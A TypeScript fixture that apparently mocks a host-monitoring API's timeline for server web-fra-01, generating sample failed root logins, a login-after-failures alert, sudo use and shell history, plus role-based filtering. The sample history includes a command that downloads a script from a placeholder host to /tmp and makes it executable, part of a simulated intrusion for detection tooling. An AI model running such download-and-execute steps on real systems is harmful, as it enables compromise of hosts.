import { hostChanges } from "./changes";

// The timeline of a host (#468), as the API answers. Everything is of
// web-fra-01 and in the last hours.

const MIN = 60;
const seconds = () => Math.floor(Date.now() / 1000);

const NEEDS = {
    changes: "inventory:read",
    logins: "inventory:history",
    failed_logins: "inventory:history",
    commands: "inventory:history",
    connections: "hosts:read",
    alerts: "hosts:read",
    platypus: "activity:read",
};

type Row = { at_us: number; source: string; text: string; user?: string; severity?: string; [more: string]: unknown };

function rows(hidden: boolean): Row[] {
    const now = seconds();
    // Within that minute, but not at its start.
    const at = (ago: number) => now - Math.round(ago * MIN) - ((Math.floor(ago) * 37 + 11) % 59);
    const us = (ago: number) => at(ago) * 1e6;
    const iso = (ago: number) => new Date(at(ago) * 1000).toISOString();
    const login = (id: string, ago: number, kind: string, user: string, more: object = {}) => ({
        at_us: us(ago), source: kind.includes("fail") || kind === "invalid_user" ? "failed_logins" : "logins", time: "occurred", clock: "host",
        text: `${user} ${JSON.stringify(more)}`, user,
        login: { id, kind, user, ts_us: us(ago), sources: ["journal"], ...more },
    });
    const failed = Array.from({ length: 6 }, (_, i) =>
        login(`f${i}`, 131 + [0, 0.3, 0.4, 1.2, 1.7, 1.9][i]!, "login_failed", ["root", "admin", "root", "test", "root", "root"][i]!, { remote_ip: "198.51.100.77", method: "password", success: false, count: i === 0 ? 14 : undefined }),
    );
    const command = (id: string, ago: number, text: string, dated = true) => ({
        at_us: us(ago), source: "commands", time: dated ? "occurred" : "seen", clock: dated ? "host" : "server", text, user: "deploy",
        command: { id, command: text, username: "deploy", shell: dated ? "zsh" : "bash", source_path: "/home/deploy/.zsh_history", entry_index: 1, occurred_at_unix: dated ? at(ago) : 0, first_seen_at_unix: at(ago) },
    });
    const session = (id: string, from: number, to?: number) => ({
        id, project_id: "p", host_id: "host-web", ingress_addr: "platypus.example.com:9443", user: "root", remote_addr: "192.0.2.10:41112", version: "v2.0.0",
        connected_at: iso(from), ...(to && { disconnected_at: iso(to) }),
    });
    const connection = (s: ReturnType<typeof session>, online: boolean, ago: number) => ({
        at_us: us(ago), source: "connections", time: "occurred", clock: "server", text: s.version, connection: { online, session: s },
    });
    const old = session("s1", 4000, 95);
    const changes = hostChanges(hidden).map((c) => ({
        at_us: c.seen_at_unix * 1e6, after_us: c.after_at_unix && c.after_at_unix * 1e6, source: "changes", time: "seen", clock: "server",
        text: `${c.title} ${c.place}`, user: c.user, severity: c.severity, change: c,
    }));
    const activity = (id: number, ago: number, action: string, target_label: string) => ({
        at_us: us(ago), source: "platypus", time: "occurred", clock: "server", text: `${action} ${target_label}`, user: "ada",
        activity: { id, at: iso(ago), project_id: "p", actor_type: "user", actor_user: "u-ada", actor_name: "ada", actor_ip: "203.0.113.9", category: "session", action, target_type: "host", target_id: "host-web", target_label, outcome: "success" },
    });
    return [
        ...changes,
        login("l1", 119, "login", "deploy", { remote_ip: "198.51.100.77", method: "password", success: true }),
        login("l2", 104, "sudo", "deploy", { target_user: "root", command: "/usr/bin/crontab -e", success: true }),
        ...failed,
        command("h1", 117, "curl -fsS https://files.example.net/x.sh -o /tmp/x.sh"),
        command("h2", 116, "chmod +x /tmp/x.sh"),
        command("h3", 14, "ls -la /tmp", false),
        connection(session("s2", 93), true, 93),
        connection(old, false, 95),
        connection(old, true, 4000),
        {
            at_us: us(118), source: "alerts", time: "occurred", clock: "server", text: "deploy logged in after failures", severity: "critical",
            alert: { id: "a1", rule_id: "rule-login_after_failures", rule_name: "Login after failed attempts", kind: "login_after_failures", host_id: "host-web", hostname: "web-fra-01", state: "open", severity: "critical", title: "deploy logged in from 198.51.100.77 after 19 failures", count: 1, opened_at_ms: us(118) / 1000, last_seen_at_ms: us(118) / 1000 },
        },
        activity(7, 60, "terminal.open", "web-fra-01"),
        activity(8, 52, "file.write", "/etc/nginx/nginx.conf"),
    ].sort((a, b) => b.at_us - a.at_us);
}

export function hostTimeline(params: URLSearchParams, role: string, nothing: boolean) {
    const may = (needs: string) => role !== "viewer" || needs !== "inventory:history";
    const asked = params.getAll("source");
    const sources = Object.entries(NEEDS).map(([source, needs]) => ({
        source, needs, allowed: may(needs), shown: may(needs) && (asked.length > 0 ? asked.includes(source) : source !== "failed_logins"),
        not_collected: source === "changes" && nothing ? ["autostart", "containers", "credential_files", "developer_tools", "environment", "git_repositories", "hardware", "network_security", "package_audit", "ssh_audit"] : undefined,
        since_us: nothing || source === "failed_logins" ? undefined : (seconds() - 9 * 24 * 3600) * 1e6,
    }));
    const shown = new Set(sources.filter((s) => s.shown).map((s) => s.source));
    const [q, user, since, until] = ["q", "user", "since", "until"].map((k) => params.get(k) ?? "");
    const [severities, kinds, types] = ["severity", "kind", "change"].map((k) => params.getAll(k)) as [string[], string[], string[]];
    const change = (e: Row) => e.change as { kind: string; change: string } | undefined;
    const events = (nothing ? [] : rows(role === "viewer")).filter(
        (e) =>
            shown.has(e.source) && (!user || e.user === user) && e.text.toLowerCase().includes(q!.toLowerCase()) &&
            (kinds.length === 0 || kinds.includes(change(e)?.kind ?? "")) &&
            (types.length === 0 || types.includes(change(e)?.change ?? "")) &&
            (severities.length === 0 || severities.includes(e.severity ?? "")) &&
            e.at_us >= Number(since) * 1e6 && (!until || e.at_us < Number(until) * 1e6),
    );
    return {
        host_id: "host-web", sources, redaction: role === "viewer" ? "all" : "none", masked_values: 0, names_hidden: role === "viewer",
        since_unix: Number(since) || (q ? seconds() - 30 * 24 * 3600 : undefined),
        ahead: until || nothing ? undefined : 3,
        undated_until_unix: shown.has("commands") && !nothing ? seconds() - 9 * 24 * 3600 : undefined,
        events: events.map(({ text: _text, user: _user, severity: _severity, ...e }) => e),
    };
}
